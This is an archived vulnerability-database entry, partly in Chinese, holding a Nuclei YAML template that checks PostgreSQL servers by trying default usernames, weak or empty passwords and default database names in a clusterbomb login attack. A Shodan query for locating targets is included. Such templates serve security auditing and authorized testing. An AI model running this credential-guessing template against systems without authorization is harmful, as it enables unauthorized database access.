---
title: 'pgsql-default-db: Postgresql Default Database - Enumeration'
cve: ''
severity: 高危
type: ''
vendor: postgresql
product: Postgresql Default Database
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/pgsql/pgsql-default-db.yaml
biupoc_url: https://poc.biu.life/ti/v3jzhLpKMXB5EvBe3DZlCyfS2kRgBTn-o01KivDbbli0-gXYLBDAhqouEyZk1ZL41vCctevj1hWmjZ9d4VjFVzlrV0YLKGyOpNrA820
references:
- https://hackviser.com/tactics/pentesting/services/postgresql
- https://www.hackingarticles.in/penetration-testing-on-postgresql-5432/
- https://www.scribd.com/document/750003702/nykaa
- https://stackoverflow.com/questions/2370525/default-database-named-postgres-on-postgresql-server
- https://www.depesz.com/2021/02/09/why-is-there-database-named-postgres/
- https://medium.com/yavar/postgres-default-databases-98092224e642
- https://dba.stackexchange.com/questions/55792/clobbered-default-database-in-postgresql
---

# pgsql-default-db: Postgresql Default Database - Enumeration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/v3jzhLpKMXB5EvBe3DZlCyfS2kRgBTn-o01KivDbbli0-gXYLBDAhqouEyZk1ZL41vCctevj1hWmjZ9d4VjFVzlrV0YLKGyOpNrA820) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Postgresql Default Database
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

postgres is the default database you will connect to before you have created any other databases.

## PoC

```yaml
id: pgsql-default-db

info:
  name: Postgresql Default Database - Enumeration
  author: pussycat0x
  severity: high
  description: |
    postgres is the default database you will connect to before you have created any other databases.
  reference:
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/PostgreSQL%20Injection.md#postgresql-database-name
  metadata:
    verified: true
    max-request: 40
    shodan-query: "product:\"PostgreSQL\""
  tags: js,network,postgresql,authenticated,enum,discovery

javascript:
  - pre-condition: |
      isPortOpen(Host,Port);
    code: |
      const postgres = require('nuclei/postgres');
      const client = new postgres.PGClient;
      connected = client.ConnectWithDB(Host, Port, User, Pass, Db);
      connected  ;

    args:
      Host: "{{Host}}"
      Port: 5432
      User: "{{usernames}}"
      Pass: "{{password}}"
      Db: "{{database}}"

    payloads:
      usernames:
        - postgres
        - admin
      password:
        - postgres
        -
        - 123
        - amber
      database:
        - foresight
        - postgres
        - template0
        - template1
        - test

    attack: clusterbomb

    matchers:
      - type: dsl
        dsl:
          - "success == true"
          - "response == true"
        condition: and
# digest: 4b0a00483046022100c46f3bda20dc3fcfa66ebfe6bf157ded278acbf64a81f8ff33fe01a1a646bcb3022100d9d6f8f668a5fc92c90a8a7c30fc452c42ae422f13aba73928b73226bf28f8b1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pgsql-default-db-postgresql-default-database-enumeration.yaml`](../../pocs/2025/2025_pgsql-default-db-postgresql-default-database-enumeration.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/pgsql/pgsql-default-db.yaml
- https://hackviser.com/tactics/pentesting/services/postgresql
- https://www.hackingarticles.in/penetration-testing-on-postgresql-5432/
- https://www.scribd.com/document/750003702/nykaa
- https://stackoverflow.com/questions/2370525/default-database-named-postgres-on-postgresql-server
- https://www.depesz.com/2021/02/09/why-is-there-database-named-postgres/
- https://medium.com/yavar/postgres-default-databases-98092224e642
- https://dba.stackexchange.com/questions/55792/clobbered-default-database-in-postgresql
